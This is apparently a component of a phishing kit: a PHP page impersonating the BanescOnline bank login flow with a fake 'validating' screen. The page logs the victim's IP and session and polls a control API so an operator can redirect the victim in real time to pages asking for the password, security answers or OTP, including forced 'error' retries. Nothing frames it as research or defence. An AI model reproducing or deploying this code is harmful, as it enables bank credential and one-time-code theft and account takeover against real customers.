<?php
@session_start();
require_once __DIR__ . '/config.php';

$sidRaw = $_GET['sid'] ?? ($_SESSION['user_sid'] ?? '');
$sid = limpiarId((string)$sidRaw);
if ($sid === '') {
    $sid = 'usr_' . date('His') . '_' . substr(md5(uniqid((string)mt_rand(), true)), 0, 6);
}
$_SESSION['user_sid'] = $sid;

$sesiones = cargarSesiones();
if (!isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    $sesiones[$sid] = [
        'ip' => obtenerIpCliente(),
        'estado' => 'En espera',
        'destino' => 'carga',
        'ultimo_latido' => time(),
    ];
}

$s =& $sesiones[$sid];
$s['ip'] = obtenerIpCliente();
$s['ultimo_latido'] = time();
$s['desconectado_pendiente_desde'] = null;
$s['estado_conexion'] = '🟢 Activo';

$pasoQuery = strtolower(trim((string)($_GET['paso'] ?? '')));
if ($pasoQuery !== '') {
    $s['paso_carga'] = $pasoQuery;
}

$pasoActual = strtolower((string)($s['paso_carga'] ?? 'usuario'));
if ($pasoActual === 'clave' || $pasoActual === 'credenciales' || $pasoActual === 'password') {
    $mensajeCarga = 'Validando credenciales... Por favor espere...';
} elseif ($pasoActual === 'preguntas' || $pasoActual === 'seguridad') {
    $mensajeCarga = 'Validando respuestas de seguridad... Por favor espere...';
} else {
    $mensajeCarga = 'Validando usuario... Por favor espere...';
}

guardarSesiones($sesiones);
?>
<!DOCTYPE html>
<html lang="es">
<head>
  <meta charset="utf-8"/>
  <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no"/>
  <title>BanescOnline — Validando información</title>
  <style>
    * { box-sizing: border-box; -webkit-tap-highlight-color: transparent; }
    html, body {
      margin: 0; padding: 0; width: 100%; height: 100%; min-height: 100vh;
      background-color: #ffffff; color: #3d423f;
      font-family: -apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif;
    }
    .pantalla-carga {
      position: relative; width: 100%; min-height: 100vh; background-color: #ffffff;
      display: flex; flex-direction: column; align-items: center; justify-content: center; padding: 24px;
    }
    .loader-bloque {
      display: flex; flex-direction: column; align-items: center;
    }
    .emblema-esferas {
      position: relative; width: 46px; height: 40px; margin-bottom: 14px;
    }
    .esfera {
      position: absolute; border-radius: 50%;
    }
    .esfera-verde {
      width: 12px; height: 12px; background: #2e7d32; top: 3px; left: 20px; z-index: 2;
    }
    .esfera-azul {
      width: 11px; height: 11px; background: #1c3d8f; top: 16px; left: 6px; z-index: 2;
    }
    .esfera-roja {
      width: 14px; height: 14px; background: #d62828; top: 12px; left: 16px; z-index: 3;
    }
    .semiaro-rojo {
      position: absolute; width: 34px; height: 18px;
      border-bottom: 4.5px solid #d62828;
      border-left: 3px solid transparent;
      border-right: 3px solid transparent;
      border-radius: 0 0 22px 22px;
      bottom: 2px; left: 5px; z-index: 1;
    }
    .barra-verde-track {
      position: relative;
      width: 250px; max-width: 82vw; height: 3px;
      background-color: #d9ece0;
      border-radius: 2px;
      overflow: hidden;
    }
    .barra-verde-progreso {
      position: absolute;
      top: 0; bottom: 0; left: 0;
      width: 45%;
      background-color: #167a3b;
      border-radius: 2px;
      animation: deslizar-barra 1.35s ease-in-out infinite;
    }
    .texto-estado {
      margin: 10px 0 0; text-align: center; font-size: 13px; line-height: 1.4;
      color: #454a47; font-weight: 500;
    }
    @keyframes deslizar-barra {
      0% { left: -45%; width: 45%; }
      50% { left: 25%; width: 55%; }
      100% { left: 100%; width: 45%; }
    }
  </style>
</head>
<body>
  <main class="pantalla-carga" aria-live="polite" aria-busy="true">
    <div class="loader-bloque">
      <div class="emblema-esferas" role="status" aria-label="Cargando">
        <span class="esfera esfera-verde"></span>
        <span class="esfera esfera-azul"></span>
        <span class="esfera esfera-roja"></span>
        <span class="semiaro-rojo"></span>
      </div>
      <div class="barra-verde-track" aria-hidden="true">
        <div class="barra-verde-progreso"></div>
      </div>
      <p id="texto-carga" class="texto-estado"><?php echo htmlspecialchars($mensajeCarga, ENT_QUOTES, 'UTF-8'); ?></p>
    </div>
  </main>

  <script>
    (function() {
      const sid = <?php echo json_encode($sid); ?>;
      const textoCargaEl = document.getElementById('texto-carga');
      const destinos = {
        'index': `index.php?sid=${encodeURIComponent(sid)}`,
        'index_err': `index.php?sid=${encodeURIComponent(sid)}&error=1`,
        'preguntas': `preguntas.php?sid=${encodeURIComponent(sid)}`,
        'preguntas_err': `preguntas.php?sid=${encodeURIComponent(sid)}&error=1`,
        'clave': `clave.php?sid=${encodeURIComponent(sid)}`,
        'clave_err': `clave.php?sid=${encodeURIComponent(sid)}&error=1`,
        'otp': `otp.php?sid=${encodeURIComponent(sid)}`
      };

      function aplicarTextoPorPaso(paso) {
        if (!textoCargaEl || !paso) return;
        const p = String(paso).toLowerCase();
        if (p === 'clave' || p === 'credenciales' || p === 'password') {
          textoCargaEl.textContent = 'Validando credenciales... Por favor espere...';
        } else if (p === 'preguntas' || p === 'seguridad') {
          textoCargaEl.textContent = 'Validando respuestas de seguridad... Por favor espere...';
        } else {
          textoCargaEl.textContent = 'Validando usuario... Por favor espere...';
        }
      }

      const latido = () => fetch(`api.php?action=latido&sid=${encodeURIComponent(sid)}`, { method: 'POST', keepalive: true }).catch(() => {});
      const consultarEstado = () => {
        fetch(`api.php?action=estado&sid=${encodeURIComponent(sid)}&t=${Date.now()}`, { cache: 'no-store' })
          .then(r => r.json())
          .then(data => {
            if (!data || !data.ok) return;
            if (data.paso_carga) {
              aplicarTextoPorPaso(data.paso_carga);
            }
            const dest = String(data.destino || 'carga');
            if (dest !== 'carga' && destinos[dest]) {
              window.location.replace(destinos[dest]);
            }
          })
          .catch(() => {});
      };

      latido();
      consultarEstado();
      setInterval(latido, 8000);
      setInterval(consultarEstado, 1500);

      const salida = () => {
        const url = `api.php?action=desconectar&sid=${encodeURIComponent(sid)}`;
        if (navigator.sendBeacon) navigator.sendBeacon(url, '');
        else fetch(url, { method: 'POST', keepalive: true }).catch(() => {});
      };
      document.addEventListener('visibilitychange', () => document.visibilityState === 'hidden' ? salida() : latido());
      window.addEventListener('pagehide', salida);
    })();
  </script>
</body>
</html>
